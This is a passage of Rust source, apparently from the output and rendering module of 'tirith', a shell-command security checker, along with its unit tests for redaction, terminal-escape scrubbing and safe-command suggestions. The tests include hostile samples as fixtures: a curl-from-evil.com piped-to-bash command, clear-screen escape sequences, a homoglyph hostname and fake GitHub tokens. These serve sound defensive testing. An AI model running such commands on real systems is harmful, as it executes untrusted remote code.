                result.push_str(&sanitize_field(&run, compiled));
                run.clear();
            }
            // Suspicious chars are confusable letters (non-ASCII), never ASCII
            // escape introducers, so a single-char scrub is safe here.
            let safe = sanitize_field(ch.encode_utf8(&mut [0u8; 4]), compiled);
            if use_color {
                result.push_str("\x1b[41m\x1b[97m"); // red bg, white fg
                result.push_str(&safe);
                result.push_str("\x1b[0m");
            } else {
                result.push('[');
                result.push_str(&safe);
                result.push(']');
            }
        } else {
            run.push(ch);
        }
        byte_offset += ch.len_utf8();
    }
    if !run.is_empty() {
        result.push_str(&sanitize_field(&run, compiled));
    }

    result
}

/// Write human-readable output to stderr, respecting color preferences.
/// Uses the no-color path when stderr is not a TTY or `NO_COLOR` is set.
pub fn write_human_auto(verdict: &Verdict, warn_only: bool) -> std::io::Result<()> {
    write_human_auto_with_patterns(verdict, warn_only, &[])
}

/// Pattern-aware stderr renderer; see [`write_human_with_patterns`].
pub fn write_human_auto_with_patterns(
    verdict: &Verdict,
    warn_only: bool,
    custom_patterns: &[String],
) -> std::io::Result<()> {
    let color = crate::style::use_color_for(crate::style::Stream::Stderr);
    let mut invocation = HumanInvocationWriter::new(std::io::stderr().lock(), color);
    write_human_to_invocation_with_patterns(verdict, warn_only, custom_patterns, &mut invocation)?;
    invocation.finish()
}

/// Write the `--suggest-safe-command` block: a safer command when one exists,
/// else an honest "no automatic rewrite" line, plus the per-rule remediation.
/// Advisory output only; never affects exit codes.
pub fn write_safe_suggestions(
    suggestions: &[SafeSuggestion],
    custom_patterns: &[String],
    mut w: impl Write,
) -> std::io::Result<()> {
    if suggestions.is_empty() {
        return Ok(());
    }
    let stream = crate::style::Stream::Stderr;
    let heading = if suggestions.iter().any(|s| s.safe_command.is_some()) {
        "tirith: safer alternative"
    } else {
        "tirith: what you can do"
    };
    writeln!(w, "{}", crate::style::bold(heading, stream))?;
    for s in suggestions {
        let rule_id = sanitize_suggestion_line(&s.rule_id, custom_patterns);
        let rationale = sanitize_suggestion_line(&s.rationale, custom_patterns);
        let remediation = sanitize_suggestion_line(&s.remediation, custom_patterns);
        writeln!(w, "  {rule_id}")?;
        if let Some(cmd) = s.safe_command.as_ref() {
            // Redacting an executable suggestion would create bytes that were
            // never analyzed. Terminal/layout sanitization has the same identity
            // consequence. Match the JSON contract and withhold the executable
            // whenever its safe display projection differs from the verified
            // bytes; guidance remains available below.
            let redacted = crate::redact::redact_with_custom(cmd, custom_patterns);
            let display = sanitize_suggestion_line(cmd, custom_patterns);
            if redacted == *cmd && display == *cmd {
                writeln!(w, "    {} {display}", crate::style::bold("try:", stream))?;
            } else {
                writeln!(
                    w,
                    "    {} executable command omitted because redaction would change the verified bytes",
                    crate::style::bold("try:", stream)
                )?;
            }
        }
        writeln!(w, "    why: {rationale}")?;
        if !remediation.is_empty() {
            writeln!(
                w,
                "    {} {}",
                crate::style::bold("fix:", stream),
                remediation
            )?;
        }
    }
    Ok(())
}

/// Produce one terminal-safe physical line for a suggestion field. Redaction
/// happens before display sanitization so a malicious custom-pattern match
/// cannot introduce controls, and layout bytes are rendered visibly rather
/// than allowing a field to escape its intended line.
fn sanitize_suggestion_line(value: &str, custom_patterns: &[String]) -> String {
    let redacted = crate::redact::redact_with_custom(value, custom_patterns);
    let projected = project_public_text(&redacted);
    let text = crate::redact::redact_sanitize_redact(&projected, custom_patterns);
    escape_human_layout(text)
}

/// Write human-readable output without ANSI colors.
#[cfg(test)]
fn write_human_no_color(
    verdict: &Verdict,
    warn_only: bool,
    custom_patterns: &[String],
    w: impl Write,
) -> std::io::Result<()> {
    let mut invocation = HumanInvocationWriter::new(w, false);
    let compiled = crate::redact::CompiledCustomPatterns::new(custom_patterns);
    write_captured_policy_diagnostics_human(&compiled, &mut invocation)?;
    write_human_no_color_into(verdict, warn_only, &compiled, &mut invocation)?;
    invocation.finish()
}

fn write_human_no_color_into(
    verdict: &Verdict,
    warn_only: bool,
    compiled: &crate::redact::CompiledCustomPatterns,
    mut w: impl Write,
) -> std::io::Result<()> {
    let view = HumanVerdict::new(verdict, compiled)?;
    let verdict = &view.display;
    if verdict.findings.is_empty() {
        return Ok(());
    }
    let is_warn_only_block = warn_only && verdict.action == Action::Block;
    let action_str = human_action_label(verdict.action, warn_only);

    if let Some(ref reason) = verdict.escalation_reason {
        writeln!(
            w,
            "tirith: {action_str} (escalated: {})",
            sanitize_field(reason, compiled)
        )?;
    } else {
        writeln!(w, "tirith: {action_str}")?;
    }

    write_analysis_coverage_note(view.original, &mut w)?;

    for (index, finding) in verdict.findings.iter().enumerate() {
        writeln!(
            w,
            "  [{}] {} — {}",
            finding.severity,
            finding.rule_id,
            sanitize_field(&finding.title, compiled)
        )?;
        view.write_description(index, compiled, &mut w)?;

        for evidence in &finding.evidence {
            if let Evidence::HomoglyphAnalysis {
                raw,
                escaped,
                suspicious_chars,
            } = evidence
            {
                writeln!(w)?;
                let visual = format_visual_with_brackets(raw, suspicious_chars, compiled);
                writeln!(w, "    Visual:  {visual}")?;
                writeln!(w, "    Escaped: {}", sanitize_field(escaped, compiled))?;

                if !suspicious_chars.is_empty() {
                    writeln!(w)?;
                    writeln!(w, "    Suspicious bytes:")?;
                    for sc in suspicious_chars {
                        writeln!(
                            w,
                            "      {:08x}: {} {:6} {}",
                            sc.offset,
                            sanitize_field(&sc.hex_bytes, compiled),
                            sanitize_field(&sc.codepoint, compiled),
                            sanitize_field(&sc.description, compiled)
                        )?;
                    }
                }
            }
        }

        let fix = crate::rule_explanations::remediation(finding.rule_id);
        if !fix.is_empty() {
            writeln!(w, "    Fix: {fix}")?;
        }
    }

    if verdict.action == Action::Block {
        write_block_advisories(&view, compiled, &mut w)?;
    }

    if verdict.action == Action::Block && verdict.bypass_available {
        if is_warn_only_block {
            writeln!(
                w,
                "  This hook reports warn-only mode; inspect activation with tirith doctor --quick."
            )?;
            writeln!(
                w,
                "  Run tirith doctor --simulate-enter for a disposable Bash allow/block probe."
            )?;
        } else {
            writeln!(
                w,
                "  Bypass policy is enabled; tirith check --shell <shell> provides exact-input recovery eligibility."
            )?;
        }
    }

    Ok(())
}

/// Format a string with brackets around suspicious characters (for no-color mode).
///
/// `raw` is untrusted, so it is scrubbed of terminal-control / zero-width bytes
/// before emission (F11). Marker placement stays byte-exact: each run of
/// non-suspicious chars is sanitized as a unit (so multi-byte ESC sequences are
/// stripped whole, not split), and the bracket boundaries are keyed off the
/// ORIGINAL `raw` byte offsets, so the highlight never desyncs.
fn format_visual_with_brackets(
    raw: &str,
    suspicious_chars: &[crate::verdict::SuspiciousChar],
    compiled: &crate::redact::CompiledCustomPatterns,
) -> String {
    use std::collections::HashSet;

    let suspicious_offsets: HashSet<usize> = suspicious_chars.iter().map(|sc| sc.offset).collect();

    let mut result = String::new();
    let mut run = String::new();
    let mut byte_offset = 0;

    for ch in raw.chars() {
        if suspicious_offsets.contains(&byte_offset) {
            if !run.is_empty() {
                result.push_str(&sanitize_field(&run, compiled));
                run.clear();
            }
            let safe = sanitize_field(ch.encode_utf8(&mut [0u8; 4]), compiled);
            result.push('[');
            result.push_str(&safe);
            result.push(']');
        } else {
            run.push(ch);
        }
        byte_offset += ch.len_utf8();
    }
    if !run.is_empty() {
        result.push_str(&sanitize_field(&run, compiled));
    }

    result
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::verdict::{Action, Evidence, Finding, RuleId, Severity, Timings, Verdict};

    #[test]
    fn broad_custom_dlp_preserves_json_actions_and_suggestion_ids() {
        let verdict = block_verdict_with_bypass();
        let suggestions = vec![SafeSuggestion {
            rule_id: "plain_http_to_sink".into(),
            safe_command: Some("echo operator-secret".into()),
            rationale: "operator-secret".into(),
            remediation: "operator-secret".into(),
        }];
        let mut bytes = Vec::new();
        write_json_with_suggestions(&verdict, &["(?s).+".into()], Some(&suggestions), &mut bytes)
            .unwrap();
        let value: serde_json::Value = serde_json::from_slice(&bytes).unwrap();
        assert_eq!(value["schema_version"], 3);
        assert_eq!(value["action"], "block");
        assert_eq!(value["findings"][0]["rule_id"], "plain_http_to_sink");
        assert_eq!(value["findings"][0]["severity"], "HIGH");
        assert_eq!(
            value["safe_suggestions"][0]["rule_id"],
            "plain_http_to_sink"
        );
        assert!(value["safe_suggestions"][0].get("safe_command").is_none());
        assert!(!String::from_utf8(bytes)
            .unwrap()
            .contains("operator-secret"));
    }

    #[test]
    fn recovery_is_explicit_schema_four_and_remains_typed_under_broad_dlp() {
        let verdict = block_verdict_with_bypass();
        let advice = crate::recovery::for_command(
            &verdict,
            "echo recovery-private | sh",
            crate::tokenize::ShellType::Posix,
        );
        let mut bytes = Vec::new();
        write_json_with_recovery(
            &verdict,
            &["(?s).+".into()],
            None,
            Some(&advice),
            false,
            &mut bytes,
        )
        .unwrap();
        let value: serde_json::Value = serde_json::from_slice(&bytes).unwrap();
        assert_eq!(value["schema_version"], 4);
        assert_eq!(value["action"], "block");
        assert_eq!(value["recovery"]["schema_version"], 1);
        assert_eq!(value["recovery"]["bypass"], "eligible");
        assert_eq!(value["recovery"]["execution_permitted"], false);
        assert!(!String::from_utf8(bytes)
            .unwrap()
            .contains("recovery-private"));
    }

    fn warn_verdict_with_approval(description: &str) -> Verdict {
        let mut verdict = block_verdict_with_bypass();
        verdict.findings[0].rule_id = RuleId::LookalikeTld;
        verdict.findings[0].severity = Severity::Medium;
        verdict.action = Action::Warn;
        crate::approval::apply_approval(
            &mut verdict,
            &crate::approval::ApprovalMetadata {
                requires_approval: true,
                timeout_secs: 0,
                fallback: "block".to_string(),
                rule_id: "lookalike_tld".to_string(),
                description: description.to_string(),
            },
        );
        verdict
    }

    #[test]
    fn json_approval_metadata_follows_the_active_gate_and_projects_its_description() {
        let custom = "APPROVAL_CUSTOM_SECRET";
        let credential = format!("ghp_{}", "Q".repeat(36));
        let mut verdict = warn_verdict_with_approval(&format!(
            "Review {custom} {credential} at /Users/alice/project/private \u{1b}[31m"
        ));
        for requires_approval in [None, Some(false), Some(true)] {
            verdict.requires_approval = requires_approval;
            let mut bytes = Vec::new();
            write_json(&verdict, &[regex::escape(custom)], &mut bytes).unwrap();
            let value: serde_json::Value = serde_json::from_slice(&bytes).unwrap();
            assert_eq!(value["action"], "warn");
            assert_eq!(value["requires_approval"], requires_approval == Some(true));
            if requires_approval == Some(true) {
                assert_eq!(value["approval_timeout_secs"], 0);
                assert_eq!(value["approval_fallback"], "block");
                assert_eq!(value["approval_rule"], "lookalike_tld");
                let description = value["approval_description"].as_str().unwrap();
                assert!(description.contains("REDACTED"), "{description}");
                assert!(!description.contains('\u{1b}'), "{description}");
            } else {
                for key in [
                    "approval_timeout_secs",
                    "approval_fallback",
                    "approval_rule",
                    "approval_description",
                ] {
                    assert!(value.get(key).is_none(), "inactive {key}: {value}");
                }
            }
            let output = String::from_utf8(bytes).unwrap();
            assert!(!output.contains(custom), "{output}");
            assert!(!output.contains(&credential), "{output}");
            assert!(!output.contains("/Users/alice"), "{output}");
        }
    }

    #[test]
    fn json_warning_acknowledgement_remains_required_without_an_approval_rule() {
        let mut verdict = warn_verdict_with_approval("stale approval metadata");
        verdict.action = Action::WarnAck;
        verdict.requires_approval = None;
        let mut bytes = Vec::new();
        write_json(&verdict, &[], &mut bytes).unwrap();
        let value: serde_json::Value = serde_json::from_slice(&bytes).unwrap();
        assert_eq!(value["action"], "warn_ack");
        assert_eq!(value["requires_approval"], true);
        assert!(value.get("approval_rule").is_none());
        assert!(value.get("approval_fallback").is_none());
    }

    fn block_verdict_with_bypass() -> Verdict {
        let mut v = Verdict::from_findings(
            vec![Finding {
                rule_id: RuleId::PlainHttpToSink,
                severity: Severity::High,
                title: "Plain HTTP URL in execution context".to_string(),
                description: "test".to_string(),
                evidence: vec![Evidence::Url {
                    raw: "http://evil.com/x.sh".to_string(),
                }],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            }],
            3,
            Timings {
                tier0_ms: 0.0,
                tier1_ms: 0.0,
                tier2_ms: None,
                tier3_ms: None,
                total_ms: 0.0,
            },
        );
        // from_findings sets action based on severity; ensure it's Block for this test
        v.action = Action::Block;
        v.bypass_available = true;
        v
    }

    #[test]
    fn write_human_no_color_warn_only_renders_detected() {
        let verdict = block_verdict_with_bypass();
        let mut buf = Vec::new();
        write_human_no_color(&verdict, true, &[], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();
        assert!(
            !out.contains("BLOCKED"),
            "warn-only must not render BLOCKED: {out}"
        );
        assert!(
            out.contains("DETECTED (shell hook cannot block in preexec mode"),
            "warn-only must render DETECTED with explanation: {out}"
        );
        assert!(
            !out.contains("Bypass policy"),
            "warn-only must replace the Bypass hint: {out}"
        );
        assert!(
            out.contains("inspect activation"),
            "warn-only must render activation guidance: {out}"
        );
    }

    #[test]
    fn write_human_no_color_plain_renders_blocked() {
        let verdict = block_verdict_with_bypass();
        let mut buf = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();
        assert!(
            out.contains("BLOCKED"),
            "default must still render BLOCKED: {out}"
        );
        assert!(
            !out.contains("DETECTED"),
            "default must not render DETECTED: {out}"
        );
        assert!(
            out.contains("exact-input recovery eligibility"),
            "context-free output must require exact-input recovery eligibility: {out}"
        );
    }

    #[test]
    fn warn_only_flag_does_not_reach_write_json() {
        // Invariant: `write_json` takes a `Verdict` (no warn_only parameter),
        // so the flag literally cannot be serialized into machine output.
        // This test pins down the shape — any refactor that passes warn_only
        // into write_json would require updating this assertion too, which
        // is the review bar the plan wants.
        let verdict = block_verdict_with_bypass();
        let mut buf = Vec::new();
        write_json(&verdict, &[], &mut buf).unwrap();
        let json = String::from_utf8(buf).unwrap();
        assert!(
            !json.contains("warn_only"),
            "JSON must not carry warn_only: {json}"
        );
        assert!(
            !json.contains("DETECTED"),
            "JSON must not carry the DETECTED banner string: {json}"
        );
    }

    #[test]
    fn write_json_findings_carry_remediation() {
        // Each finding in JSON must gain a `remediation` field flattened in
        // alongside rule_id/severity/title.
        let verdict = block_verdict_with_bypass();
        let mut buf = Vec::new();
        write_json(&verdict, &[], &mut buf).unwrap();
        let v: serde_json::Value = serde_json::from_slice(&buf).unwrap();
        let finding = &v["findings"][0];
        assert_eq!(finding["rule_id"], "plain_http_to_sink");
        // remediation present and equal to the canonical per-rule advice.
        assert_eq!(
            finding["remediation"].as_str().unwrap(),
            crate::rule_explanations::remediation(RuleId::PlainHttpToSink)
        );
    }

    #[test]
    fn write_json_omits_safe_suggestions_when_none() {
        // Default `write_json` must not emit a `safe_suggestions` key at all.
        let verdict = block_verdict_with_bypass();
        let mut buf = Vec::new();
        write_json(&verdict, &[], &mut buf).unwrap();
        let v: serde_json::Value = serde_json::from_slice(&buf).unwrap();
        assert!(v.get("safe_suggestions").is_none());
    }

    #[test]
    fn write_json_with_suggestions_embeds_them() {
        let verdict = block_verdict_with_bypass();
        let sugg = crate::safe_command::suggest(
            "curl http://evil.com/x.sh | bash",
            crate::tokenize::ShellType::Posix,
            &verdict,
        );
        let mut buf = Vec::new();
        write_json_with_suggestions(&verdict, &[], Some(&sugg), &mut buf).unwrap();
        let v: serde_json::Value = serde_json::from_slice(&buf).unwrap();
        let arr = v["safe_suggestions"].as_array().unwrap();
        assert_eq!(arr.len(), 1);
        assert_eq!(arr[0]["rule_id"], "plain_http_to_sink");
    }

    #[test]
    fn shared_json_writer_redacts_then_caps_without_clearing_pending_approval() {
        let canary = "C02_WRITER_SECRET_CANARY";
        let verdict = warn_verdict_with_approval(&format!("Review {canary}"));
        let suggestions = vec![SafeSuggestion {
            rule_id: "plain_http_to_sink".to_string(),
            safe_command: None,
            rationale: canary.repeat(30_000),
            remediation: "r".repeat(300_000),
        }];
        let mut buf = Vec::new();
        write_json_with_suggestions(
            &verdict,
            &[regex::escape(canary)],
            Some(&suggestions),
            &mut buf,
        )
        .unwrap();

        assert!(buf.len() <= crate::verdict::MAX_PRESENTATION_BYTES);
        let value: serde_json::Value = serde_json::from_slice(&buf).unwrap();
        assert_eq!(value["action"], "warn");
        assert_eq!(value["requires_approval"], true);
        assert_eq!(value["summary"]["requires_approval"], true);
        assert_eq!(value["approval_timeout_secs"], 0);
        assert_eq!(value["approval_fallback"], "block");
        assert_eq!(value["approval_rule"], "lookalike_tld");
        assert!(value["approval_description"]
            .as_str()
            .unwrap()
            .contains("REDACTED"));
        assert_eq!(value["presentation_truncated"], true);
        assert!(!String::from_utf8(buf).unwrap().contains(canary));
    }

    #[test]
    fn shared_json_writer_embeds_captured_policy_diagnostics_safely() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let custom = "C02_OUTPUT_POLICY_DIAGNOSTIC_CANARY";
        let github = format!("ghp_{}", "a1B2c3D4".repeat(5));
        let source = format!(
            "{}\u{1b}[31m{}-{}\u{200b}{}",
            &github[..17],
            &github[17..],
            &custom[..13],
            &custom[13..]
        );
        let _capture = crate::policy::PolicyDiagnosticCapture::start();
        let _ = crate::policy::Policy::load_from_yaml("[", Some(&source));
        let verdict = Verdict::allow_fast(1, Timings::default());
        let mut bytes = Vec::new();

        write_json_with_suggestions(&verdict, &[regex::escape(custom)], None, &mut bytes).unwrap();
        let serialized = String::from_utf8(bytes).unwrap();
        let value: serde_json::Value = serde_json::from_str(&serialized).unwrap();

        assert!(!serialized.contains(&github));
        assert!(!serialized.contains(custom));
        assert!(!serialized.contains("\\u001b"));
        assert!(!serialized.contains("\\u200b"));
        assert!(value["policy_diagnostics_count"]
            .as_u64()
            .is_some_and(|count| count >= 1));
        let diagnostics = value["policy_diagnostics"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(serde_json::Value::as_str)
            .collect::<Vec<_>>()
            .join(" ");
        assert!(diagnostics.contains("[REDACTED:GitHub PAT]"));
        assert!(diagnostics.contains("[REDACTED:custom]"));
    }

    #[test]
    fn human_color_and_no_color_paths_redact_custom_url_secrets_before_bounding() {
        let canary = "C02_HUMAN_URL_SECRET";
        let mut verdict = block_verdict_with_bypass();
        verdict.findings[0].title = format!("blocked {canary}");
        verdict.findings[0].description = format!("url carried {canary}");
        verdict.findings[0].evidence = vec![Evidence::Url {
            raw: format!("https://example.test/install?token={canary}"),
        }];
        let patterns = vec![regex::escape(canary)];

        for color_path in [true, false] {
            let mut buf = Vec::new();
            if color_path {
                write_human_with_patterns(&verdict, false, &patterns, &mut buf).unwrap();
            } else {
                write_human_no_color(&verdict, false, &patterns, &mut buf).unwrap();
            }
            let rendered = String::from_utf8(buf).unwrap();
            assert!(!rendered.contains(canary), "raw custom secret: {rendered}");
            assert!(rendered.contains("[REDACTED:custom]"), "{rendered}");
            assert!(
                !rendered.contains("Review an exception: tirith trust add"),
                "redaction changed the original trust target, so no runnable trust command is valid: {rendered}"
            );
            assert!(rendered.contains("trust this target manually"));
        }
    }

    #[test]
    fn public_human_writer_arity_remains_compatible() {
        let verdict = block_verdict_with_bypass();
        let mut output = Vec::new();
        write_human(&verdict, false, &mut output).unwrap();
        assert!(String::from_utf8(output).unwrap().contains("tirith:"));
        let _old_auto_signature: fn(&Verdict, bool) -> std::io::Result<()> = write_human_auto;
    }

    #[test]
    fn human_color_and_no_color_paths_have_a_final_streaming_byte_cap() {
        use crate::verdict::SuspiciousChar;

        let suspicious = (0..64)
            .map(|_| SuspiciousChar {
                offset: 0,
                character: 'x',
                codepoint: String::new(),
                description: String::new(),
                hex_bytes: String::new(),
            })
            .collect::<Vec<_>>();
        let findings = (0..32)
            .map(|_| Finding {
                rule_id: RuleId::MixedScriptInLabel,
                severity: Severity::High,
                title: "homoglyph".to_string(),
                description: "rendering amplification".to_string(),
                evidence: (0..16)
                    .map(|_| Evidence::HomoglyphAnalysis {
                        raw: "x".to_string(),
                        escaped: "x".to_string(),
                        suspicious_chars: suspicious.clone(),
                    })
                    .collect(),
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            })
            .collect();
        let verdict = Verdict::from_findings(findings, 3, Timings::default());

        for color_path in [true, false] {
            let mut output = Vec::new();
            if color_path {
                write_human_with_patterns(&verdict, false, &[], &mut output).unwrap();
            } else {
                write_human_no_color(&verdict, false, &[], &mut output).unwrap();
                assert!(!output.contains(&0x1b));
            }
            assert!(output.len() <= crate::verdict::MAX_PRESENTATION_BYTES);
            assert!(String::from_utf8(output)
                .unwrap()
                .contains("[presentation truncated:"));
        }
    }

    #[test]
    fn one_invocation_writer_caps_verdict_and_suggestions_with_one_marker() {
        let mut verdict = block_verdict_with_bypass();
        verdict.findings[0].description = "d".repeat(crate::verdict::MAX_PRESENTATION_BYTES * 2);
        let suggestions = vec![SafeSuggestion {
            rule_id: "plain_http_to_sink".to_string(),
            safe_command: None,
            rationale: "r".repeat(crate::verdict::MAX_PRESENTATION_BYTES),
            remediation: "m".repeat(crate::verdict::MAX_PRESENTATION_BYTES),
        }];
        let mut output = Vec::new();
        let mut invocation = HumanInvocationWriter::new(&mut output, false);
        write_human_to_invocation_with_patterns(&verdict, false, &[], &mut invocation).unwrap();
        write_safe_suggestions(&suggestions, &[], &mut invocation).unwrap();
        invocation.finish().unwrap();

        assert!(output.len() <= crate::verdict::MAX_PRESENTATION_BYTES);
        let rendered = String::from_utf8(output).unwrap();
        assert_eq!(rendered.matches("[presentation truncated:").count(), 1);
    }

    #[test]
    fn write_json_with_suggestions_withholds_command_changed_by_redaction() {
        // A SafeSuggestion's `safe_command` re-embeds the original command/URL,
        // so a secret the caller asked to redact via `custom_patterns` would be
        // reintroduced verbatim into JSON unless the suggestion is redacted too.
        // Build a suggestion whose rewrite carries the secret, then assert the
        // raw secret never reaches the serialized output. The rewritten string
        // has not been analyzed after redaction, so the executable field must be
        // omitted rather than changed in place.
        let verdict = block_verdict_with_bypass();
        let secret = "SECRET123";
        let custom = vec![secret.to_string()];
        let sugg = vec![SafeSuggestion {
            rule_id: "curl_pipe_shell".to_string(),
            // Mirrors what `rewrite_pipe_to_shell` emits: the original URL is the
            // runner's quoted argument and Tirith is absolute. Here the URL
            // carries the custom-pattern token.
            safe_command: Some(format!(
                "'/usr/local/bin/tirith' run --capsule --script-stdin --interpreter bash 'https://evil.example/{secret}'"
            )),
            // Also plant it in the rationale to cover runtime-derived guidance.
            rationale: format!("downloads {secret} for review"),
            remediation: "review before running".to_string(),
        }];

        let mut buf = Vec::new();
        write_json_with_suggestions(&verdict, &custom, Some(&sugg), &mut buf).unwrap();
        let raw = String::from_utf8(buf).unwrap();

        // The raw secret must NOT survive anywhere in the serialized JSON.
        assert!(
            !raw.contains(secret),
            "custom-pattern secret must be redacted out of safe_suggestions JSON: {raw}"
        );
        // The redaction marker proves the rationale scrub ran.
        assert!(
            raw.contains("[REDACTED:custom]"),
            "redacted rationale must carry the custom redaction marker: {raw}"
        );

        // The suggestion structure remains, but the executable field is absent.
        let v: serde_json::Value = serde_json::from_str(&raw).unwrap();
        let arr = v["safe_suggestions"].as_array().unwrap();
        assert_eq!(arr.len(), 1);
        assert_eq!(arr[0]["rule_id"], "curl_pipe_shell");
        assert!(
            arr[0].get("safe_command").is_none(),
            "a post-verification mutation must be guidance-only: {}",
            arr[0]
        );
        // The static, secret-free fields pass through unchanged.
        assert_eq!(arr[0]["remediation"], "review before running");
    }

    #[test]
    fn json_suggestion_withholds_command_changed_only_by_public_projection() {
        let verdict = block_verdict_with_bypass();
        let suggestions = vec![SafeSuggestion {
            rule_id: "plain_http_to_sink".to_string(),
            safe_command: Some("'/Users/alice/bin/tirith' run checked-input".to_string()),
            rationale: "use the verified runner".to_string(),
            remediation: "review before running".to_string(),
        }];

        let mut buf = Vec::new();
        write_json_with_suggestions(&verdict, &[], Some(&suggestions), &mut buf).unwrap();
        let value: serde_json::Value = serde_json::from_slice(&buf).unwrap();
        let suggestion = &value["safe_suggestions"][0];
        assert!(
            suggestion.get("safe_command").is_none(),
            "a projected executable must be withheld: {suggestion}"
        );
        assert!(
            suggestion["rationale"]
                .as_str()
                .is_some_and(|text| text.contains("mandatory output projection")),
            "guidance must explain the omission: {suggestion}"
        );
        assert!(!suggestion.to_string().contains("/Users/alice"));
    }

    #[test]
    fn human_output_includes_fix_line() {
        let verdict = block_verdict_with_bypass();
        let mut buf = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();
        assert!(
            out.contains("Fix:"),
            "human output must show a Fix line: {out}"
        );
        assert!(
            out.contains(crate::rule_explanations::remediation(
                RuleId::PlainHttpToSink
            )),
            "Fix line must carry the rule's remediation: {out}"
        );
    }

    #[test]
    fn write_json_with_suggestions_recursively_scrubs_every_string_before_bounding() {
        let verdict = block_verdict_with_bypass();
        let secret = "C02_SUGGESTION_SPLIT_SECRET";
        let split = format!("{}\u{1b}[31m{}", &secret[..12], &secret[12..]);
        let suggestions = vec![SafeSuggestion {
            rule_id: format!("rule-{split}"),
            safe_command: Some(format!("echo {split}")),
            rationale: format!("reason {split}"),
            remediation: format!("fix {split}"),
        }];
        let mut output = Vec::new();

        write_json_with_suggestions(
            &verdict,
            &[regex::escape(secret)],
            Some(&suggestions),
            &mut output,
        )
        .unwrap();

        let rendered = String::from_utf8(output).unwrap();
        assert!(!rendered.contains(secret));
        assert!(!rendered.contains('\u{1b}'));
        let value: serde_json::Value = serde_json::from_str(&rendered).unwrap();
        let suggestion = &value["safe_suggestions"][0];
        assert!(suggestion["rule_id"]
            .as_str()
            .unwrap()
            .contains("[REDACTED:custom]"));
        assert!(suggestion["rationale"]
            .as_str()
            .unwrap()
            .contains("[REDACTED:custom]"));
        assert!(suggestion["remediation"]
            .as_str()
            .unwrap()
            .contains("[REDACTED:custom]"));
        assert!(suggestion.get("safe_command").is_none());
    }

    #[test]
    fn write_safe_suggestions_empty_is_silent() {
        let mut buf = Vec::new();
        write_safe_suggestions(&[], &[], &mut buf).unwrap();
        assert!(buf.is_empty(), "no suggestions → no output");
    }

    #[test]
    fn human_output_sanitizes_terminal_control_in_finding_fields() {
        // engine.rs embeds the offending URL/payload verbatim into a finding's
        // title/description. A blocklisted URL carrying terminal-control bytes
        // (here clear-screen + cursor-home) must be scrubbed before it is
        // written to the terminal (F11) — no raw ESC may reach the writer.
        let evil = "\x1b[2J\x1b[1;1Hwiped";
        let verdict = Verdict::from_findings(
            vec![Finding {
                rule_id: RuleId::PlainHttpToSink,
                severity: Severity::High,
                title: format!("Blocklisted URL {evil}"),
                description: format!("matched http://evil.example/{evil}/x.sh"),
                evidence: vec![Evidence::Url {
                    raw: "http://evil.example/x.sh".to_string(),
                }],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            }],
            3,
            Timings::default(),
        );

        // no-color path
        let mut buf = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        assert!(
            !buf.contains(&0x1b),
            "no-color human output must strip raw ESC from finding fields"
        );
        let out = String::from_utf8(buf).unwrap();
        assert!(
            out.contains("Blocklisted URL") && out.contains("wiped"),
            "surrounding text must survive sanitization: {out}"
        );

        // color path (write_human emits its own SGR for styling, so we only
        // assert the untrusted payload's clear-screen/cursor-home are gone).
        let mut cbuf = Vec::new();
        write_human_with_patterns(&verdict, false, &[], &mut cbuf).unwrap();
        let cout = String::from_utf8(cbuf).unwrap();
        assert!(
            !cout.contains("\x1b[2J") && !cout.contains("\x1b[1;1H"),
            "color human output must strip the attacker's CSI sequences: {cout}"
        );
    }

    #[test]
    fn human_finding_fields_redact_secrets_reconstituted_by_control_removal() {
        let custom = "C02_HUMAN_FINDING_CUSTOM_CANARY";
        let github = format!("ghp_{}", "a1B2c3D4".repeat(5));
        let verdict = Verdict::from_findings(
            vec![Finding {
                rule_id: RuleId::PlainHttpToSink,
                severity: Severity::High,
                title: format!("{}\u{200b}{}", &custom[..12], &custom[12..]),
                description: format!("{}\u{1b}[31m{}", &github[..18], &github[18..]),
                evidence: Vec::new(),
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            }],
            3,
            Timings::default(),
        );
        let mut bytes = Vec::new();

        write_human_no_color(&verdict, false, &[regex::escape(custom)], &mut bytes).unwrap();
        let output = String::from_utf8(bytes).unwrap();

        assert!(!output.contains(custom), "{output}");
        assert!(!output.contains(&github), "{output}");
        assert!(output.contains("[REDACTED:custom]"), "{output}");
        assert!(output.contains("[REDACTED:GitHub PAT]"), "{output}");
        assert!(!output.contains('\u{200b}'));
        assert!(!output.contains('\u{1b}'));
    }

    #[test]
    fn visual_line_sanitizes_terminal_control_in_homoglyph_raw() {
        use crate::verdict::SuspiciousChar;

        // Evidence::HomoglyphAnalysis.raw is the offending input verbatim, so a
        // payload that embeds a clear-screen CSI must be scrubbed before the
        // `Visual:` line reaches the terminal (F11). `raw` = "gіtESC[2Jub" where
        // 'і' is Cyrillic (U+0456, 2 bytes) at byte offset 1; the CSI lives in the
        // non-suspicious tail and must be stripped whole (no residual `[2J`).
        let raw = "gіt\x1b[2Jub".to_string();
        let suspicious = vec![SuspiciousChar {
            offset: 1,
            character: 'і',
            codepoint: "U+0456".to_string(),
            description: "Cyrillic 'і' (looks like Latin 'i')".to_string(),
            hex_bytes: "d1 96".to_string(),
        }];
        let verdict = Verdict::from_findings(
            vec![Finding {
                rule_id: RuleId::MixedScriptInLabel,
                severity: Severity::High,
                title: "Mixed-script hostname".to_string(),
                description: "homograph".to_string(),
                evidence: vec![Evidence::HomoglyphAnalysis {
                    raw,
                    // Keep `escaped` ASCII so the Escaped line can't be the source
                    // of any ESC byte the assertions catch.
                    escaped: "githubub".to_string(),
                    suspicious_chars: suspicious,
                }],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            }],
            3,
            Timings::default(),
        );

        // no-color path: the formatter emits only brackets, so no ESC at all may
        // appear anywhere in the output.
        let mut buf = Vec::new();
